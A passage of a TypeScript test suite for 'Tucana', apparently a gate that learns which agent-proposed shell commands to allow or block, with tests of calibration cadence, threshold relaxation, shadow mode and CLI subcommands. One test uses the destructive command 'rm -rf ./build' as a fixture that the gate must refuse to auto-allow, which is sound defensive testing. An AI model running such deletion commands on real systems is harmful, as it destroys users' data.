  it("enforces hybrid cadence (20 for allow_once, 5 for stop, immediate on 3rd repo approval)", async () => {
    const home = await makeTempDir("tucana-cadence-home-");
    const repo = await makeTempDir("tucana-cadence-repo-");
    await NodeFSP.mkdir(NodePath.join(repo, ".git"), { recursive: true });
    process.env.TUCANA_HOME = home;

    const traceFile = NodePath.join(home, "traces", "decision-trace.jsonl");
    const feedbackFile = NodePath.join(home, "traces", "feedback.jsonl");

    // 4 feedback items for distinct commands -> stop (< 5) and allow_once (< 20, < 3 approvals) skip
    const traces4 = Array.from({ length: 4 }, (_, i) =>
      makeNoulTrace({ traceId: `c-${String(i)}`, command: `npm run task:${String(i)}`, cwd: repo }),
    );
    const fb4 = traces4.map((t, i) => ({
      schema_version: "0.1.0",
      trace_id: t.trace_id,
      status: "overridden",
      corrected_label: true,
      notes: "implicit:allow_once",
      reviewed_at: `2026-12-01T10:00:0${String(i)}.000Z`,
    }));
    await writeJsonl(traceFile, traces4);
    await writeJsonl(feedbackFile, fb4);

    const stopAt4 = await maybeRunHeadlessCalibration({
      trigger: "stop",
      cwd: repo,
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      tucanaHome: home,
    });
    expect(stopAt4.ran).toBe(false);
    expect(stopAt4.feedbackDelta).toBe(4);

    const allowOnceAt4 = await maybeRunHeadlessCalibration({
      trigger: "allow_once",
      command: "npm run task:0",
      cwd: repo,
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      tucanaHome: home,
    });
    expect(allowOnceAt4.ran).toBe(false);

    // Add 5th feedback item -> stop triggers!
    await appendJsonl(traceFile, [
      makeNoulTrace({ traceId: "c-4", command: "npm run task:4", cwd: repo }),
    ]);
    await appendJsonl(feedbackFile, [
      {
        schema_version: "0.1.0",
        trace_id: "c-4",
        status: "overridden",
        corrected_label: true,
        notes: "implicit:allow_once",
        reviewed_at: "2026-12-01T10:00:05.000Z",
      },
    ]);

    const stopAt5 = await maybeRunHeadlessCalibration({
      trigger: "stop",
      cwd: repo,
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      tucanaHome: home,
    });
    expect(stopAt5.ran).toBe(true);
    expect(stopAt5.reason).toBe("stop_cadence_noul");

    // Add 3 approvals for "npm run lint:fast" -> allow_once promotes immediately even with delta=3 < 20!
    const fastTraces = [0, 1, 2].map((i) =>
      makeNoulTrace({ traceId: `fast-${String(i)}`, command: "npm run lint:fast", cwd: repo }),
    );
    await appendJsonl(traceFile, fastTraces);
    await appendJsonl(
      feedbackFile,
      fastTraces.map((t, i) => ({
        schema_version: "0.1.0",
        trace_id: t.trace_id,
        status: "overridden",
        corrected_label: true,
        notes: "implicit:allow_once",
        reviewed_at: `2026-12-01T10:01:0${String(i)}.000Z`,
      })),
    );
    const allowOncePromote = await maybeRunHeadlessCalibration({
      trigger: "allow_once",
      command: "npm run lint:fast",
      cwd: repo,
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      tucanaHome: home,
    });
    expect(allowOncePromote.ran).toBe(true);
    expect(allowOncePromote.promotedCommands).toContain("npm run lint:fast");

    // Add 17 more feedback items (delta = 20 since stopAt5 cursor!) -> allow_once triggers Noul cadence!
    const moreTraces = Array.from({ length: 17 }, (_, i) =>
      makeNoulTrace({
        traceId: `bulk-${String(i)}`,
        command: `npm run other:${String(i)}`,
        cwd: repo,
        pSafe: 0.97,
        predValue: true,
      }),
    );
    await appendJsonl(traceFile, moreTraces);
    await appendJsonl(
      feedbackFile,
      moreTraces.map((t, i) => ({
        schema_version: "0.1.0",
        trace_id: t.trace_id,
        status: "approved",
        reviewed_at: `2026-12-01T10:02:${String(i).padStart(2, "0")}.000Z`,
      })),
    );
    const allowOnceAt20 = await maybeRunHeadlessCalibration({
      trigger: "allow_once",
      command: "npm run other:16",
      cwd: repo,
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      tucanaHome: home,
    });
    expect(allowOnceAt20.ran).toBe(true);
    expect(allowOnceAt20.reason).toBe("allow_once_cadence_noul");
  });

  it("keeps headless calibration tighten-only and gates threshold relaxation behind applyThresholdRelaxation (>=50, ECE<=0.04, 0 FP)", async () => {
    const home = await makeTempDir("tucana-relax-home-");
    const policyFilePath = NodePath.join(home, "policy-calibration.json");
    const traceFile = NodePath.join(home, "traces", "decision-trace.jsonl");
    const feedbackFile = NodePath.join(home, "traces", "feedback.jsonl");

    // 49 clean samples: gate must fail!
    const traces49 = Array.from({ length: 49 }, (_, i) =>
      makeNoulTrace({
        traceId: `rel-${String(i)}`,
        command: `npm run check:${String(i)}`,
        pSafe: 0.98,
        confidence: 0.98,
        predValue: true,
      }),
    );
    const fb49 = traces49.map((t) => ({
      schema_version: "0.1.0",
      trace_id: t.trace_id,
      status: "approved",
      reviewed_at: "2026-12-01T10:00:00.000Z",
    }));
    await writeJsonl(traceFile, traces49);
    await writeJsonl(feedbackFile, fb49);

    const fail49 = await applyThresholdRelaxation({
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      policyFilePath,
    });
    expect(fail49.ok).toBe(false);

    // Add 1 more clean sample (total 50, ECE = 0.02 <= 0.04, 0 FP)
    await appendJsonl(traceFile, [
      makeNoulTrace({
        traceId: "rel-49",
        command: "npm run check:49",
        pSafe: 0.98,
        confidence: 0.98,
        predValue: true,
      }),
    ]);
    await appendJsonl(feedbackFile, [
      {
        schema_version: "0.1.0",
        trace_id: "rel-49",
        status: "approved",
        reviewed_at: "2026-12-01T10:01:00.000Z",
      },
    ]);

    // Headless calibration MUST NOT auto-relax, but MUST populate pendingThresholdSuggestion!
    const headless = await maybeRunHeadlessCalibration({
      trigger: "stop",
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      policyFilePath,
      now: "2026-12-01T10:02:00.000Z",
    });
    expect(headless.ran).toBe(true);
    expect(headless.document?.recommended_noul_thresholds.auto_allow_min).toBe(0.95);
    expect(headless.pendingThresholdSuggestion).not.toBeNull();
    expect(headless.pendingThresholdSuggestion?.suggestedAutoAllowMin).toBe(0.92);

    // Explicit applyThresholdRelaxation succeeds, updates thresholds, clears suggestion, and saves snapshot
    const applied = await applyThresholdRelaxation({
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      policyFilePath,
      now: "2026-12-01T10:03:00.000Z",
    });
    expect(applied.ok).toBe(true);
    if (applied.ok) {
      expect(applied.previousThresholds.auto_allow_min).toBe(0.95);
      expect(applied.thresholds.auto_allow_min).toBe(0.92);
    }

    const stateAfter = await readRatchetState(NodePath.join(home, "policy-ratchet-state.json"));
    expect(stateAfter.pendingThresholdSuggestion).toBeNull();

    // Add 1 false positive -> relaxation gate MUST fail!
    await appendJsonl(traceFile, [
      makeNoulTrace({
        traceId: "rel-fp",
        command: "npm run bad:cmd",
        pSafe: 0.95,
        confidence: 0.95,
        predValue: true,
      }),
    ]);
    await appendJsonl(feedbackFile, [
      {
        schema_version: "0.1.0",
        trace_id: "rel-fp",
        status: "overridden",
        corrected_label: false,
        reviewed_at: "2026-12-01T10:04:00.000Z",
      },
    ]);
    const failFp = await applyThresholdRelaxation({
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      policyFilePath,
    });
    expect(failFp.ok).toBe(false);
  });

  it("writes ONLY shadow artifact in shadow mode (via config.json or env) and never touches active policy-calibration.json", async () => {
    const home = await makeTempDir("tucana-shadow-home-");
    const repo = await makeTempDir("tucana-shadow-repo-");
    await NodeFSP.mkdir(NodePath.join(repo, ".git"), { recursive: true });
    process.env.TUCANA_HOME = home;

    const configFilePath = NodePath.join(home, "config.json");
    await updateTucanaModeConfig({ calibration_mode: "shadow" }, configFilePath);

    const traceFile = NodePath.join(home, "traces", "decision-trace.jsonl");
    const feedbackFile = NodePath.join(home, "traces", "feedback.jsonl");
    await writeJsonl(traceFile, [
      makeNoulTrace({ traceId: "sh-1", command: "npm run deploy:staging", cwd: repo }),
    ]);
    await writeJsonl(feedbackFile, [
      {
        schema_version: "0.1.0",
        trace_id: "sh-1",
        status: "overridden",
        corrected_label: true,
        notes: "implicit:always_allow",
        reviewed_at: "2026-12-01T10:00:00.000Z",
      },
    ]);

    const result = await maybeRunHeadlessCalibration({
      trigger: "always_allow",
      command: "npm run deploy:staging",
      cwd: repo,
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      configFilePath,
      tucanaHome: home,
    });
    expect(result.ran).toBe(true);
    expect(result.calibrationMode).toBe("shadow");
    expect(result.shadowWritten).toBe(true);
    expect(result.activePolicyTouched).toBe(false);
    expect(result.shadowPolicyPath).toBe(resolveShadowPolicyPath(result.policyFilePath));

    // Active policy-calibration.json MUST NOT exist!
    await expect(NodeFSP.stat(result.policyFilePath)).rejects.toThrow();

    // Shadow file MUST exist and strictly conform to schema!
    const shadowDoc = JSON.parse(
      await NodeFSP.readFile(result.shadowPolicyPath!, "utf8"),
    ) as Record<string, unknown>;
    assertStrictPolicyCalibrationSchema(shadowDoc);

    // Status reflects shadow mode & shadow candidate
    const status = await readPolicyStatus({
      cwd: repo,
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      configFilePath,
      tucanaHome: home,
    });
    expect(status.calibrationMode).toBe("shadow");
    expect(status.shadow.exists).toBe(true);
    expect(status.shadow.candidateCount).toBe(1);
    expect(status.effective.activeAllowCount).toBe(0);
  });

  it("supports policy CLI subcommands (status, calibrate, undo, rollback, apply-thresholds)", async () => {
    const home = await makeTempDir("tucana-cli-home-");
    const repo = await makeTempDir("tucana-cli-repo-");
    await NodeFSP.mkdir(NodePath.join(repo, ".git"), { recursive: true });
    process.env.TUCANA_HOME = home;

    const traceFile = NodePath.join(home, "traces", "decision-trace.jsonl");
    const feedbackFile = NodePath.join(home, "traces", "feedback.jsonl");
    const traces = Array.from({ length: 50 }, (_, i) =>
      makeNoulTrace({
        traceId: `cli-${String(i)}`,
        command: i === 0 ? "npm run deploy:staging" : `npm run check:${String(i)}`,
        cwd: repo,
        pSafe: 0.99,
        confidence: 0.99,
        predValue: true,
      }),
    );
    await writeJsonl(traceFile, traces);
    await writeJsonl(
      feedbackFile,
      traces.map((t, i) => ({
        schema_version: "0.1.0",
        trace_id: t.trace_id,
        status: "approved",
        ...(i === 0 ? { notes: "implicit:always_allow" } : {}),
        reviewed_at: "2026-12-01T10:00:00.000Z",
      })),
    );

    const captureCli = async (sub: string, args: ReadonlyArray<string>) => {
      let stdout = "";
      let stderr = "";
      const origOut = process.stdout.write.bind(process.stdout);
      const origErr = process.stderr.write.bind(process.stderr);
      process.stdout.write = ((chunk: string | Uint8Array) => {
        stdout += typeof chunk === "string" ? chunk : Buffer.from(chunk).toString("utf8");
        return true;
      }) as typeof process.stdout.write;
      process.stderr.write = ((chunk: string | Uint8Array) => {
        stderr += typeof chunk === "string" ? chunk : Buffer.from(chunk).toString("utf8");
        return true;
      }) as typeof process.stderr.write;
      process.exitCode = undefined;
      try {
        await runPolicyCli(sub, args);
        return { stdout, stderr, exitCode: process.exitCode ?? 0 };
      } finally {
        process.stdout.write = origOut;
        process.stderr.write = origErr;
        process.exitCode = undefined;
      }
    };

    const cal = await captureCli("calibrate", [
      "--cwd",
      repo,
      "--repo",
      "--ttl-days",
      "14",
      "--trace-file",
      traceFile,
      "--feedback-file",
      feedbackFile,
      "--json",
    ]);
    expect(cal.exitCode).toBe(0);
    const calJson = JSON.parse(cal.stdout) as { ran: boolean; promotedCommands: string[] };
    expect(calJson.ran).toBe(true);
    expect(calJson.promotedCommands).toContain("npm run deploy:staging");

    const status = await captureCli("status", [
      "--cwd",
      repo,
      "--trace-file",
      traceFile,
      "--feedback-file",
      feedbackFile,
      "--json",
    ]);
    expect(status.exitCode).toBe(0);
    const statusJson = JSON.parse(status.stdout) as {
      ttlDays: number;
      effective: { activeAllowCount: number };
    };
    expect(statusJson.ttlDays).toBe(14);
    expect(statusJson.effective.activeAllowCount).toBe(1);

    const undo = await captureCli("undo", [
      "--cwd",
      repo,
      "--command",
      "npm run deploy:staging",
      "--json",
    ]);
    expect(undo.exitCode).toBe(0);
    expect((JSON.parse(undo.stdout) as { ok: boolean }).ok).toBe(true);

    const rb = await captureCli("rollback", ["--cwd", repo, "--repo", "--json"]);
    expect(rb.exitCode).toBe(0);
    expect((JSON.parse(rb.stdout) as { ok: boolean }).ok).toBe(true);

    // Explicit applyThresholdRelaxation without --repo defaults to repo scope (matching calibrate)
    const apply = await captureCli("apply-thresholds", [
      "--cwd",
      repo,
      "--trace-file",
      traceFile,
      "--feedback-file",
      feedbackFile,
      "--json",
    ]);
    expect(apply.exitCode).toBe(0);
    const applyJson = JSON.parse(apply.stdout) as {
      ok: boolean;
      policyFilePath: string;
      thresholds: { auto_allow_min: number };
    };
    expect(applyJson.ok).toBe(true);
    expect(applyJson.policyFilePath).toBe(resolveRepoPolicyPath(repo, home));
    expect(applyJson.thresholds.auto_allow_min).toBeLessThan(0.95);

    const effAfterApply = await loadEffectivePolicyCalibration({ cwd: repo, tucanaHome: home });
    expect(effAfterApply.autoAllowMin).toBe(applyJson.thresholds.auto_allow_min);
  });

  it("completes headless calibration in <15ms on 100 reviewed traces", async () => {
    const home = await makeTempDir("tucana-perf-home-");
    const repo = await makeTempDir("tucana-perf-repo-");
    await NodeFSP.mkdir(NodePath.join(repo, ".git"), { recursive: true });
    process.env.TUCANA_HOME = home;

    const traceFile = NodePath.join(home, "traces", "decision-trace.jsonl");
    const feedbackFile = NodePath.join(home, "traces", "feedback.jsonl");
    const traces = Array.from({ length: 100 }, (_, i) =>
      makeNoulTrace({
        traceId: `perf-${String(i)}`,
        command: `npm run suite:${String(i % 10)}`,
        cwd: repo,
        pSafe: 0.96,
        confidence: 0.96,
        predValue: true,
      }),
    );
    await writeJsonl(traceFile, traces);
    await writeJsonl(
      feedbackFile,
      traces.map((t) => ({
        schema_version: "0.1.0",
        trace_id: t.trace_id,
        status: "approved",
        reviewed_at: "2026-12-01T10:00:00.000Z",
      })),
    );

    // Warm-up run
    await maybeRunHeadlessCalibration({
      trigger: "manual",
      cwd: repo,
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      tucanaHome: home,
    });

    const loadedTraces = await loadTracesWithFeedback(traceFile, feedbackFile);
    // oxlint-disable-next-line tucana/no-wall-clock-in-tests -- Verify pure computePolicyCalibration stays <15ms on 100 traces
    const pureStart = performance.now();
    const pureDoc = computePolicyCalibration(loadedTraces, traceFile, {
      now: "2026-12-01T10:00:00.000Z",
    });
    // oxlint-disable-next-line tucana/no-wall-clock-in-tests -- Verify pure computePolicyCalibration stays <15ms on 100 traces
    const pureElapsedMs = performance.now() - pureStart;
    expect(pureDoc.metrics.reviewed_count).toBe(100);
    expect(pureElapsedMs).toBeLessThan(15);

    const measured = await maybeRunHeadlessCalibration({
      trigger: "manual",
      cwd: repo,
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      tucanaHome: home,
    });

    expect(measured.ran).toBe(true);
    expect(measured.elapsedMs).toBeLessThan(75);
  });

  it("caps snapshots at 20, blocks unsafe always_allow without touching policy, honors TUCANA_CALIBRATION_MODE=shadow, and preserves decision-trace.jsonl", async () => {
    const home = await makeTempDir("tucana-cap-home-");
    const repo = await makeTempDir("tucana-cap-repo-");
    await NodeFSP.mkdir(NodePath.join(repo, ".git"), { recursive: true });
    process.env.TUCANA_HOME = home;

    const traceFile = NodePath.join(home, "traces", "decision-trace.jsonl");
    const feedbackFile = NodePath.join(home, "traces", "feedback.jsonl");
    await writeJsonl(traceFile, [
      makeNoulTrace({ traceId: "cap-1", command: "npm run safe:one", cwd: repo }),
    ]);
    await writeJsonl(feedbackFile, [
      {
        schema_version: "0.1.0",
        trace_id: "cap-1",
        status: "overridden",
        corrected_label: true,
        notes: "implicit:always_allow",
        reviewed_at: "2026-12-01T10:00:00.000Z",
      },
    ]);
    const traceHashBefore = sha256Hex(await NodeFSP.readFile(traceFile, "utf8"));

    // Unsafe always_allow must NOT create policy-calibration.json
    const refused = await maybeRunHeadlessCalibration({
      trigger: "always_allow",
      command: "rm -rf ./build",
      cwd: repo,
      traceFilePath: NodePath.join(home, "traces", "empty.jsonl"),
      feedbackFilePath: NodePath.join(home, "traces", "empty-fb.jsonl"),
      tucanaHome: home,
    });
    expect(refused.ran).toBe(false);
    expect(refused.reason).toBe("promotion_blocked");
    expect(refused.activePolicyTouched).toBe(false);
    await expect(NodeFSP.stat(refused.policyFilePath)).rejects.toThrow();

    // 25 calibrations cap snapshots at 20
    for (let i = 0; i < 25; i += 1) {
      await maybeRunHeadlessCalibration({
        trigger: "manual",
        cwd: repo,
        traceFilePath: traceFile,
        feedbackFilePath: feedbackFile,
        tucanaHome: home,
        now: `2026-12-01T10:${String(i).padStart(2, "0")}:00.000Z`,
      });
    }
    const state = await readRatchetState(NodePath.join(home, "policy-ratchet-state.json"));
    expect(state.snapshots).toHaveLength(20);

    // TUCANA_CALIBRATION_MODE=shadow overrides config.json "auto"
    const configFilePath = NodePath.join(home, "config.json");
    await updateTucanaModeConfig({ calibration_mode: "auto" }, configFilePath);
    process.env.TUCANA_CALIBRATION_MODE = "shadow";
    const activeBeforeShadow = await NodeFSP.readFile(resolveRepoPolicyPath(repo, home), "utf8");
    const envShadow = await maybeRunHeadlessCalibration({
      trigger: "manual",
      cwd: repo,
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      configFilePath,
      tucanaHome: home,
      now: "2026-12-01T11:00:00.000Z",
    });
    expect(envShadow.calibrationMode).toBe("shadow");
    expect(envShadow.shadowWritten).toBe(true);
    expect(envShadow.activePolicyTouched).toBe(false);
    expect(await NodeFSP.readFile(resolveRepoPolicyPath(repo, home), "utf8")).toBe(
      activeBeforeShadow,
    );

    // decision-trace.jsonl remained byte-for-byte immutable throughout
    expect(sha256Hex(await NodeFSP.readFile(traceFile, "utf8"))).toBe(traceHashBefore);
  });

  it("counts approved block rules as active in readPolicyStatus even when vetoed metadata is present", async () => {
    const home = await makeTempDir("tucana-block-status-home-");
    const repo = await makeTempDir("tucana-block-status-repo-");
    await NodeFSP.mkdir(NodePath.join(repo, ".git"), { recursive: true });
    process.env.TUCANA_HOME = home;

    const repoPolicyPath = resolveRepoPolicyPath(repo, home);
    const cmd = "npm run wipe:cache";
    const ruleId = ruleIdForCommand(cmd);
    await NodeFSP.mkdir(NodePath.dirname(repoPolicyPath), { recursive: true });
    await NodeFSP.writeFile(
      repoPolicyPath,
      JSON.stringify({
        schema_version: "0.1.0",
        generated_at: "2026-12-01T10:00:00.000Z",
        metrics: { reviewed_count: 1, ece: 0, brier_score: 0, accuracy: 1 },
        recommended_noul_thresholds: { auto_allow_min: 0.95, auto_block_max: 0.25 },
        system0_rule_candidates: [
          {
            id: ruleId,
            action: "block",
            match_type: "exact",
            command: cmd,
            approved: true,
            support_count: 1,
            source_trace_ids: ["blk-1"],
            reason: "Approved block rule",
          },
        ],
      }),
      "utf8",
    );
    await NodeFSP.writeFile(
      NodePath.join(home, "policy-ratchet-state.json"),
      JSON.stringify({
        schemaVersion: "0.1.0",
        calibrationMode: "auto",
        ttlDays: 30,
        lastCalibratedFeedbackCount: 1,
        lastCalibratedAt: "2026-12-01T10:00:00.000Z",
        ruleMetadata: {
          [`${resolveRepoScope(repo).repoKey}:${ruleId}`]: {
            ruleId,
            command: cmd,
            scope: "repo",
            repoKey: resolveRepoScope(repo).repoKey,
            policyFilePath: repoPolicyPath,
            createdAt: "2026-12-01T10:00:00.000Z",
            updatedAt: "2026-12-01T10:00:00.000Z",
            expiresAt: null,
            origin: "deny_veto",
            vetoed: true,
          },
        },
        snapshots: [],
        pendingThresholdSuggestion: null,
      }),
      "utf8",
    );

    const status = await readPolicyStatus({ cwd: repo, tucanaHome: home });
    expect(status.effective.activeBlockCount).toBe(1);
    const eff = await loadEffectivePolicyCalibration({ cwd: repo, tucanaHome: home });
    expect(eff.approvedRules).toHaveLength(1);
    expect(eff.approvedRules[0]?.action).toBe("block");
  });
});
